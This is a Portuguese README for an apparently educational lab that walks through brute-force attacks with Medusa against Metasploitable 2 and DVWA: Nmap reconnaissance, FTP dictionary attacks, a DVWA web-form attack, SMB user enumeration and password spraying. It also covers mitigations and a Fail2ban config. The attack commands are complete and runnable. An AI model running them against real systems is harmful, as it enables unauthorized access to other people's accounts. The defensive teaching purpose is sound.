# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

> Laboratório prático de auditoria de senhas em ambiente controlado, utilizando **Kali Linux** e a ferramenta **Medusa** contra **Metasploitable 2** e **DVWA**. O objetivo é compreender, na prática, como ataques de força bruta funcionam em diferentes serviços (FTP, Web e SMB) e **como se defender deles**.

![Kali Linux](https://img.shields.io/badge/Kali%20Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-Parallel%20Brute%20Force-red?style=for-the-badge)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/Ambiente-Isolado%20%2F%20Host--Only-success?style=for-the-badge)

---

> ⚠️ **Aviso legal e ético**
> Todo o conteúdo deste repositório foi produzido em um **laboratório isolado**, com máquinas virtuais **propositalmente vulneráveis** (Metasploitable 2 e DVWA), em uma **rede host-only** sem acesso à internet ou a sistemas de terceiros. As técnicas aqui demonstradas têm finalidade **exclusivamente educacional e defensiva**. Executar força bruta contra sistemas sem autorização explícita e por escrito é **crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Lei nº 14.155/2021). **Nunca** aplique estas técnicas fora de um ambiente que você controla e está autorizado a testar.

---

## 📑 Índice

1. [Visão Geral](#-1-visão-geral)
2. [Conceitos Fundamentais](#-2-conceitos-fundamentais)
3. [Arquitetura do Laboratório](#-3-arquitetura-do-laboratório)
4. [Preparação do Ambiente](#-4-preparação-do-ambiente)
5. [Reconhecimento com Nmap](#-5-reconhecimento-com-nmap)
6. [Cenário 1 — Força Bruta em FTP](#-6-cenário-1--força-bruta-em-ftp)
7. [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#-7-cenário-2--força-bruta-em-formulário-web-dvwa)
8. [Cenário 3 — Password Spraying em SMB](#-8-cenário-3--password-spraying-em-smb-com-enumeração)
9. [Validação dos Acessos](#-9-validação-dos-acessos)
10. [Medidas de Mitigação](#-10-medidas-de-mitigação)
11. [Wordlists](#-11-wordlists)
12. [Estrutura do Repositório](#-12-estrutura-do-repositório)
13. [Reflexões e Aprendizados](#-13-reflexões-e-aprendizados)
14. [Referências](#-14-referências)

---

## 🎯 1. Visão Geral

Este projeto documenta, de ponta a ponta, a montagem de um laboratório de testes de intrusão e a execução de **três cenários de ataque de força bruta** com o **Medusa**, um dos *crackers* de login paralelos mais rápidos do Kali Linux.

| Cenário | Serviço | Técnica | Ferramentas |
|---------|---------|---------|-------------|
| 1 | FTP (porta 21) | Dicionário com múltiplos usuários | Medusa, Nmap |
| 2 | HTTP (DVWA) | Automação de formulário web | Medusa (`web-form`), Nmap |
| 3 | SMB (porta 445) | *Password spraying* + enumeração | Medusa (`smbnt`), enum4linux, Nmap |

Ao final, cada cenário é acompanhado de **recomendações de mitigação**, mostrando o outro lado da moeda: como o *blue team* se protege desses ataques.

---

## 📚 2. Conceitos Fundamentais

### 2.1 O que é um ataque de força bruta?

É a tentativa sistemática de adivinhar uma credencial (senha, chave, token) **testando muitas combinações** até encontrar a correta. Ele explora a fraqueza mais comum da segurança: **senhas fracas, padrão ou reutilizadas**.

### 2.2 Principais variações

| Variação | Descrição | Risco explorado |
|----------|-----------|-----------------|
| **Brute force puro** | Testa *todas* as combinações possíveis de caracteres | Senhas curtas |
| **Ataque de dicionário** | Usa uma lista de senhas prováveis (*wordlist*) | Senhas comuns/previsíveis |
| **Password spraying** | Testa **poucas senhas** contra **muitos usuários** | Bloqueio por tentativas + senhas corporativas padrão |
| **Credential stuffing** | Reutiliza credenciais vazadas de outros serviços | Reutilização de senha |

> 💡 O **password spraying** é especialmente perigoso porque "espalha" as tentativas: testar `Senha@123` em 500 contas, uma vez cada, raramente dispara o bloqueio por "muitas tentativas na mesma conta".

### 2.3 Por que o Medusa?

O **Medusa** é um utilitário de *brute force* de login **paralelo, modular e por *thread***. Suas principais características:

- **Paralelismo real:** testa vários hosts, usuários e serviços simultaneamente (`-t`).
- **Modular:** cada protocolo é um módulo `.mod` independente (`ftp`, `ssh`, `smbnt`, `web-form`, `mysql`, etc.).
- **Flexível:** aceita usuário/senha únicos ou listas, em qualquer combinação.

**Medusa × Hydra (THC-Hydra):** ambos resolvem o mesmo problema. O Medusa tende a ser mais estável em testes paralelos contra múltiplos hosts e tem design modular; o Hydra costuma ser mais flexível em formulários HTTP complexos. Neste laboratório o foco é o **Medusa**, mas aponto alternativas com Hydra onde fizer sentido.

### 2.4 Anatomia de um comando Medusa

```bash
medusa -h <alvo> -U <lista_usuarios> -P <lista_senhas> -M <modulo> [opções]
```

| Flag | Função |
|------|--------|
| `-h` | Host alvo único (`-H` para lista de hosts) |
| `-u` | Usuário único (`-U` para lista de usuários) |
| `-p` | Senha única (`-P` para lista de senhas) |
| `-M` | Módulo/serviço a atacar (ex.: `ftp`, `smbnt`, `web-form`) |
| `-t` | Nº de *logins* simultâneos (*threads*) |
| `-f` | Para no **primeiro** sucesso por host |
| `-F` | Para no **primeiro** sucesso global |
| `-n` | Porta customizada |
| `-O` | Arquivo de log de saída |
| `-v` | Nível de verbosidade (0–6) |

---

## 🏗️ 3. Arquitetura do Laboratório

O ambiente é 100% isolado: duas máquinas virtuais no **VirtualBox**, ligadas por uma **rede host-only** (ou "rede interna"), **sem placa em modo *bridge***, garantindo que nenhum pacote escape para a rede real.

```
                 ┌─────────────────────────────────────────────┐
                 │          Host (Windows / Linux)             │
                 │                                             │
                 │   VirtualBox — Rede Host-Only (vboxnet0)    │
                 │   ┌───────────────┐     ┌────────────────┐  │
                 │   │  Kali Linux   │     │ Metasploitable │  │
                 │   │  (Atacante)   │────▶│      2         │  │
                 │   │ 192.168.56.101│     │  192.168.56.102│  │
                 │   │               │     │  + DVWA        │  │
                 │   │ Medusa, Nmap  │     │  FTP/SMB/HTTP  │  │
                 │   └───────────────┘     └────────────────┘  │
                 │            ⚠ Sem acesso à internet          │
                 └─────────────────────────────────────────────┘
```

| Máquina | Função | IP (exemplo) | Recursos sugeridos |
|---------|--------|--------------|--------------------|
| **Kali Linux** | Atacante (*red team*) | `192.168.56.101` | 2 vCPU / 2–4 GB RAM |
| **Metasploitable 2** | Alvo vulnerável | `192.168.56.102` | 1 vCPU / 512 MB–1 GB RAM |

> 📌 Os IPs são exemplos. Confirme sempre os endereços reais com `ip a` (Kali) e `ifconfig` (Metasploitable) após subir as VMs.

---

## ⚙️ 4. Preparação do Ambiente

### 4.1 Download das imagens

- **Kali Linux** (imagem pronta para VirtualBox): https://www.kali.org/get-kali/
- **Metasploitable 2**: https://sourceforge.net/projects/metasploitable/
- **DVWA** já vem **pré-instalado no Metasploitable 2** (acessível via navegador).

### 4.2 Configurar a rede host-only no VirtualBox

1. **Arquivo → Ferramentas → Gerenciador de Rede** (ou *Host Network Manager*).
2. Crie/confirme um adaptador host-only (ex.: `vboxnet0`, faixa `192.168.56.0/24`).
3. Em **cada VM** → *Configurações → Rede*:
   - Adaptador 1 → **Conectado a: Placa de rede exclusiva de hospedeiro (Host-only)**.
   - Selecione o adaptador criado.
4. (Opcional, mas recomendado) **desabilite** qualquer adaptador em modo *Bridge/NAT* nas VMs de teste, para manter o isolamento.

### 4.3 Verificar conectividade

No **Metasploitable 2** (login padrão: `msfadmin` / `msfadmin`):

```bash
ifconfig          # anote o IP, ex. 192.168.56.102
```

No **Kali Linux**:

```bash
ip a              # confirme o IP, ex. 192.168.56.101
ping -c 3 192.168.56.102   # testa a comunicação entre as VMs
```

Se o `ping` responde, o laboratório está pronto. ✅

---

## 🔎 5. Reconhecimento com Nmap

Antes de atacar, **mapeamos** o alvo. Força bruta às cegas é ineficiente — primeiro descobrimos **quais serviços estão abertos**.

```bash
# Varredura completa de portas + detecção de versão de serviço
nmap -sV -p- 192.168.56.102 -oN images/nmap_full.txt
```

Saída típica do Metasploitable 2 (resumida):

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
23/tcp   open  telnet      Linux telnetd
80/tcp   open  http        Apache httpd 2.2.8   ((Ubuntu) DAV/2)   ← DVWA
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X                    ← SMB
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X                    ← SMB
3306/tcp open  mysql       MySQL 5.0.51a
```

Destacamos os três alvos deste laboratório: **21 (FTP)**, **80 (HTTP/DVWA)** e **445 (SMB)**.

Scripts úteis de enumeração do próprio Nmap:

```bash
# Enumera usuários e compartilhamentos SMB
nmap --script smb-enum-users,smb-enum-shares -p 445 192.168.56.102
```

---

## 🟥 6. Cenário 1 — Força Bruta em FTP

**Serviço:** `vsftpd 2.3.4` na porta 21.
**Objetivo:** descobrir credenciais válidas testando uma wordlist contra vários usuários.

### 6.1 Verificar o módulo

```bash
medusa -d | grep ftp      # confirma que o módulo ftp.mod existe
```

### 6.2 Ataque com usuário único

```bash
medusa -h 192.168.56.102 -u msfadmin -P wordlists/passwords.txt -M ftp -t 4 -f
```

### 6.3 Ataque com lista de usuários **e** lista de senhas

```bash
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M ftp \
       -t 4 \
       -f \
       -O images/ftp_resultado.log
```

**Flags usadas:**
- `-U` / `-P` → percorre cada combinação usuário × senha.
- `-t 4` → 4 tentativas paralelas (equilíbrio entre velocidade e estabilidade).
- `-f` → para assim que achar uma credencial válida para o host.
- `-O` → salva o log para evidência.

### 6.4 Resultado esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

> ✅ **Validação:** credencial `msfadmin:msfadmin` confirmada. A senha é **idêntica ao usuário** — o exemplo clássico de senha trivial.

---

## 🟦 7. Cenário 2 — Força Bruta em Formulário Web (DVWA)

**Alvo:** página *Brute Force* da **DVWA** (`/dvwa/vulnerabilities/brute/`), com nível de segurança **`low`**.
**Objetivo:** automatizar tentativas de login via formulário HTTP com o módulo `web-form`.

### 7.1 Preparar a DVWA

1. Acesse `http://192.168.56.102/dvwa/` pelo navegador do Kali.
2. Faça login padrão: `admin` / `password`.
3. Em **DVWA Security**, ajuste o nível para **`low`**.
4. Abra **DevTools (F12) → Application/Storage → Cookies** e anote:
   - `PHPSESSID` (ex.: `abcdef1234567890`)
   - `security=low`

### 7.2 Entender o formulário

Na dificuldade *low*, a página de *Brute Force* envia os dados via **GET**:

```
GET /dvwa/vulnerabilities/brute/?username=admin&password=senha&Login=Login
```

Mensagem de **falha** exibida na página: `Username and/or password incorrect.`
→ usamos esse texto como **sinal de negação** (`DENY-SIGNAL`).

### 7.3 Comando Medusa (`web-form`)

```bash
medusa -h 192.168.56.102 \
       -u admin \
       -P wordlists/passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
       -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m HEADER:"Cookie:security=low; PHPSESSID=SEU_PHPSESSID_AQUI" \
       -t 3 \
       -O images/dvwa_resultado.log
```

**Pontos-chave:**
- `^USER^` e `^PASS^` → *placeholders* substituídos a cada tentativa.
- `DENY-SIGNAL` → se o texto aparece na resposta, o login **falhou**; se não aparece, foi **sucesso**.
- `HEADER:"Cookie:..."` → sem o cookie de sessão válido, a DVWA redireciona para o login e o ataque não funciona.

### 7.4 Resultado esperado

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

### 7.5 Nota técnica — CSRF e níveis mais altos

A página de **login** da DVWA (`login.php`) usa um token anti-CSRF (`user_token`) que muda a cada requisição — por isso atacamos a página de *Brute Force* interna, que no nível *low* **não** tem essa proteção. Nos níveis **medium/high**, o token dinâmico quebra o `web-form` simples; nesses casos a abordagem usual é um script (Python + `requests`) que lê o token a cada requisição, ou o Hydra com `http-get-form`:

```bash
# Alternativa com Hydra (http-get-form)
hydra -l admin -P wordlists/passwords.txt 192.168.56.102 \
      http-get-form "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: security=low; PHPSESSID=SEU_PHPSESSID"
```

---

## 🟩 8. Cenário 3 — Password Spraying em SMB (com enumeração)

**Serviço:** Samba (SMB) nas portas 139/445.
**Objetivo:** primeiro **enumerar usuários**, depois aplicar **password spraying** (uma senha → muitos usuários).

### 8.1 Enumeração de usuários

Antes do ataque, descobrimos **quem** existe no alvo:

```bash
# Opção A — enum4linux (clássico para SMB/Samba)
enum4linux -U 192.168.56.102

# Opção B — script NSE do Nmap
nmap --script smb-enum-users -p 445 192.168.56.102
```

Usuários típicos revelados no Metasploitable 2: `msfadmin`, `user`, `service`, `postgres`, `sys`, `klog`, `root`.
→ salvos em [`wordlists/users.txt`](wordlists/users.txt).

### 8.2 Password spraying com Medusa (`smbnt`)

A ideia do *spraying* é **inverter a lógica**: em vez de muitas senhas para um usuário, testamos **uma senha de cada vez** contra **todos** os usuários. Isso reduz a chance de disparar bloqueios por conta.

```bash
# Testa UMA senha contra TODOS os usuários enumerados
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 \
       -O images/smb_spray.log
```

Para espalhar **várias** senhas, uma a uma (mantendo o conceito de *spraying*), repetimos trocando o `-p`, ou usamos `-P` com `-t 1` e intervalos:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -t 1
```

### 8.3 Resultado esperado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: user     Password: user     [SUCCESS]
```

> 🔎 Observação: no Metasploitable 2 vários usuários têm senha = nome do usuário, o que torna o *spraying* extremamente eficaz — exatamente o cenário que queremos aprender a **evitar** em produção.

---

## ✅ 9. Validação dos Acessos

Encontrar a credencial é só metade do trabalho — confirmamos que ela **realmente** concede acesso.

**FTP:**
```bash
ftp 192.168.56.102
# Name: msfadmin   Password: msfadmin  → 230 Login successful.
```

**SMB (listar compartilhamentos autenticado):**
```bash
smbclient -L //192.168.56.102 -U msfadmin
```

**Web (DVWA):** efetuar login no navegador com a credencial descoberta e confirmar acesso ao painel.

Cada sucesso deve ser registrado com **captura de tela** na pasta [`/images`](images/) para compor as evidências do relatório.

---

## 🛡️ 10. Medidas de Mitigação

A parte mais importante do exercício: **como se defender**. Cada vulnerabilidade explorada tem um controle correspondente.

### 10.1 Controles gerais (todos os serviços)

| Controle | Como ajuda |
|----------|-----------|
| **Política de senhas fortes** | Mínimo 12+ caracteres, complexidade e bloqueio de senhas comuns inviabilizam dicionário |
| **MFA / 2FA** | Mesmo com a senha correta, o atacante não passa do segundo fator |
| **Bloqueio de conta / *lockout*** | Bloqueia a conta após *N* tentativas falhas (cuidado com DoS) |
| **Rate limiting / throttling** | Atrasa progressivamente novas tentativas, tornando o ataque inviável no tempo |
| **Fail2ban / IPS** | Bane automaticamente o IP de origem após tentativas suspeitas |
| **Monitoramento e alertas (SIEM)** | Detecta picos de falhas de login e dispara resposta a incidentes |
| **Princípio do menor privilégio** | Reduz o impacto caso uma conta seja comprometida |
| **Desativar serviços/contas não usados** | Menos portas e usuários = menor superfície de ataque |

### 10.2 Específico por serviço

**FTP**
- Substituir FTP por **SFTP/FTPS** (tráfego e credenciais criptografados).
- Preferir **autenticação por chave** a senha.
- Restringir por IP (firewall) e desativar login anônimo.

**Web (formulários de login)**
- **CAPTCHA** / reCAPTCHA após algumas falhas.
- Tokens **anti-CSRF** dinâmicos (como fazem os níveis medium/high da DVWA).
- *Lockout* e *rate limiting* por conta **e** por IP.
- Mensagens de erro **genéricas** ("usuário ou senha inválidos") para não vazar quais usuários existem.

**SMB**
- Desativar **SMBv1** (legado e inseguro).
- Política de *lockout* no domínio para frear *password spraying*.
- Monitorar o Event ID 4625 (falha de logon) em massa.
- Segmentação de rede e firewall nas portas 139/445.

### 10.3 Exemplo prático — Fail2ban para FTP

```ini
# /etc/fail2ban/jail.local
[vsftpd]
enabled  = true
port     = ftp
filter   = vsftpd
logpath  = /var/log/vsftpd.log
maxretry = 5         # 5 falhas...
bantime  = 3600      # ...resultam em 1 hora de banimento do IP
findtime = 600
```

---

## 📝 11. Wordlists

Wordlists **simples e didáticas**, criadas para o laboratório (não são dicionários de cracking reais):

- [`wordlists/users.txt`](wordlists/users.txt) — usuários enumerados/esperados no Metasploitable 2.
- [`wordlists/passwords.txt`](wordlists/passwords.txt) — senhas fracas/comuns para demonstração.

> 💡 No Kali, a wordlist mais conhecida para testes reais é a **`rockyou.txt`**, em `/usr/share/wordlists/rockyou.txt` (pode precisar de `gunzip rockyou.txt.gz`). Para este laboratório didático, listas curtas são suficientes e mais rápidas.

---

## 🗂️ 12. Estrutura do Repositório

```
medusa-bruteforce-lab/
├── README.md                 # esta documentação
├── .gitignore
├── wordlists/
│   ├── users.txt             # usuários-alvo
│   └── passwords.txt         # senhas de demonstração
├── scripts/
│   └── recon.sh              # script de reconhecimento (Nmap + enumeração)
└── images/                   # capturas de tela das evidências (adicione as suas)
    └── .gitkeep
```

---

## 💭 13. Reflexões e Aprendizados

- **Força bruta não é "mágica", é estatística.** O ataque só funciona contra senhas previsíveis. Senha forte + MFA praticamente elimina o vetor.
- **Enumeração vale ouro.** Descobrir usuários válidos antes de atacar (SMB/Nmap) multiplica a eficiência — e é por isso que mensagens de erro devem ser genéricas.
- **Password spraying burla o *lockout*.** Entender a diferença entre "muitas senhas por conta" e "uma senha por muitas contas" mudou minha visão sobre por que políticas de bloqueio, sozinhas, não bastam.
- **Red team ensina blue team.** Cada comando ofensivo que executei tem um controle defensivo direto. Pensar no ataque é a melhor forma de projetar a defesa.
- **O ambiente isolado é inegociável.** Todo o aprendizado só é ético e legal porque aconteceu em VMs propositalmente vulneráveis, em rede fechada.

---

## 📖 14. Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação (foofus.net)](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — SourceForge](https://sourceforge.net/projects/metasploitable/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- [Fail2ban — Documentação](https://github.com/fail2ban/fail2ban)

---

<div align="center">

**Desenvolvido como desafio de projeto da [Digital Innovation One (DIO)](https://www.dio.me/)**
🔒 *Segurança ofensiva a serviço da defesa* 🔒

</div>
